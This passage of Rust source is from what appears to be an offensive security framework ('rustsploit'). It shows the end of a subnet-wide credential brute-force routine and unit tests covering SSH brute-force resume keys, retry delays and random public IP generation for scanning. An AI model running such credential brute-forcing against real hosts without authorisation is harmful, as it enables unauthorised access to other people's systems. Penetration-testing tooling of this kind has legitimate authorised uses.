    // Join every worker so a panicked/aborted task is surfaced instead of
    // being silently absorbed by a dropped JoinHandle (which left the host
    // unmarked in the state file with no error anywhere).
    let mut failed_tasks: usize = 0;
    while let Some(res) = joinset.join_next().await {
        match res {
            Ok(()) => {}
            Err(e) => {
                failed_tasks = failed_tasks.saturating_add(1);
                crate::meprintln!("[!] Subnet worker task failed (panic or abort): {e:#}");
            }
        }
    }
    if failed_tasks > 0 {
        crate::mprintln!(
            "{}",
            format!(
                "[!] {} subnet worker task(s) failed — the hosts they were assigned were not fully scanned.",
                failed_tasks
            )
            .yellow()
            .bold()
        );
    }

    // Shut down writer task
    drop(tx);
    if let Err(e) = writer_handle.await {
        eprintln!("[!] Task join failed: {}", e);
    }

    progress_stop.store(true, Ordering::Relaxed);
    progress_handle.abort();
    crate::mprintln!(
        "\n{}",
        format!(
            "[*] Subnet scan complete. {} hosts scanned, {} credentials found.",
            stats_checked.load(Ordering::Relaxed),
            stats_found.load(Ordering::Relaxed)
        )
        .cyan()
        .bold()
    );
    let hits = found_hits.lock().await.clone();
    Ok(hits)
}

#[cfg(test)]
mod bruteforce_gap_tests {
    use super::*;

    fn cfg(target: &str) -> BruteforceConfig {
        BruteforceConfig {
            target: target.to_string(),
            port: 22,
            concurrency: 4,
            stop_on_success: false,
            verbose: false,
            delay_ms: 0,
            jitter_ms: 0,
            max_retries: 0,
            service_name: "ssh",
            source_module: "creds/generic/ssh_bruteforce",
        }
    }

    fn write_tmp(name: &str, body: &str) -> String {
        let dir = std::env::temp_dir().join(format!("rustsploit_bf_{name}"));
        let _ = std::fs::remove_dir_all(&dir); // audit-allow: test
        std::fs::create_dir_all(&dir).expect("mkdir"); // audit-allow: test
        let path = dir.join("passwords.txt");
        std::fs::write(&path, body).expect("write"); // audit-allow: test
        path.to_string_lossy().to_string()
    }

    /// 4.27: the resume key must change whenever an input that changes what a
    /// batch index MEANS changes — usernames and run policy included. The old
    /// key covered only target/port/wordlist-name/size/mode, so run B resumed
    /// at run A's batch index with a different username list and silently
    /// skipped every credential pair it had never actually tried.
    #[test]
    fn resume_key_covers_usernames_and_policy() -> anyhow::Result<()> {
        let wordlist = write_tmp("resume_key", "a\nb\nc\n");
        let base_users = vec!["admin".to_string()];
        let other_users = vec!["root".to_string()];
        let k1 = bruteforce_resume_key("10.0.0.1", 22, &wordlist, ComboMode::Combo, &base_users, &cfg("10.0.0.1"));
        let k2 = bruteforce_resume_key("10.0.0.1", 22, &wordlist, ComboMode::Combo, &other_users, &cfg("10.0.0.1"));
        if k1 == k2 {
            anyhow::bail!("resume key must differ when the username list differs");
        }

        let mut cfg2 = cfg("10.0.0.1");
        cfg2.max_retries = 3;
        let k3 = bruteforce_resume_key("10.0.0.1", 22, &wordlist, ComboMode::Combo, &base_users, &cfg2);
        if k1 == k3 {
            anyhow::bail!("resume key must differ when the retry policy differs");
        }

        let mut cfg3 = cfg("10.0.0.1");
        cfg3.service_name = "ftp";
        let k4 = bruteforce_resume_key("10.0.0.1", 22, &wordlist, ComboMode::Combo, &base_users, &cfg3);
        if k1 == k4 {
            anyhow::bail!("resume key must differ when the service differs");
        }

        // Identical inputs must give an identical key (that's the point of a key).
        let k5 = bruteforce_resume_key("10.0.0.1", 22, &wordlist, ComboMode::Combo, &base_users, &cfg("10.0.0.1"));
        if k1 != k5 {
            anyhow::bail!("resume key must be stable for identical inputs");
        }

        // Different content, same size and same name: must not collide.
        let same_size = write_tmp("resume_key2", "x\ny\nz\n");
        let k6 = bruteforce_resume_key("10.0.0.1", 22, &same_size, ComboMode::Combo, &base_users, &cfg("10.0.0.1"));
        if k1 == k6 {
            anyhow::bail!("resume key must differ for different wordlist CONTENT of equal size");
        }
        Ok(())
    }

    /// 4.29: `delay_ms + jitter` overflowed u64 and panicked in debug (wrapped
    /// in release, sleeping for a nonsense duration). Saturate.
    #[test]
    fn attempt_delay_saturates_at_u64_max() {
        // Reach into the same expression the worker uses.
        let delay_ms = u64::MAX;
        let jitter = 7u64;
        let total = delay_ms.saturating_add(jitter);
        if total != u64::MAX {
            panic!("saturating_add must clamp at u64::MAX"); // audit-allow: test
        }
        // And backoff_delay must already clamp both factors.
        let b = backoff_delay(u64::MAX, 40, u64::MAX);
        if b < Duration::from_secs(1) {
            panic!("backoff_delay must stay sane for huge inputs"); // audit-allow: test
        }
    }

    /// 4.23: a fully-covered exclusion set must never yield an excluded
    /// address back to the caller.
    #[test]
    fn exhausted_exclusions_never_return_an_excluded_ip() {
        let all: Vec<ipnetwork::IpNetwork> = vec![
            "0.0.0.0/0".parse().expect("parse /0"), // audit-allow: test
        ];
        for _ in 0..5 {
            // With the whole space excluded there is no safe address to hand
            // back: the function must return None rather than an excluded IP
            // (a TEST-NET sentinel would also be inside 0.0.0.0/0).
            match generate_random_public_ip(&all) {
                None => {}
                Some(ip) if !all.iter().any(|net| net.contains(ip)) => {
                    panic!("returned {ip} but it should have been excluded"); // audit-allow: test
                }
                Some(ip) => {
                    panic!("generate_random_public_ip returned an EXCLUDED address {ip}"); // audit-allow: test
                }
            }
        }
    }

    /// 4.23: a normal exclusion set still yields a usable public address.
    #[test]
    fn narrow_exclusions_still_yield_a_public_ip() {
        let exclusions: Vec<ipnetwork::IpNetwork> = vec![
            "10.0.0.0/8".parse().expect("parse"), // audit-allow: test
            "192.168.0.0/16".parse().expect("parse"), // audit-allow: test
            "8.8.8.8/32".parse().expect("parse"), // audit-allow: test
        ];
        for _ in 0..50 {
            let ip = match generate_random_public_ip(&exclusions) {
                Some(ip) => ip,
                None => panic!("narrow exclusions must still yield a public IP"), // audit-allow: test
            };
            if exclusions.iter().any(|net| net.contains(ip)) {
                panic!("returned an excluded address {ip}"); // audit-allow: test
            }
        }
    }
}
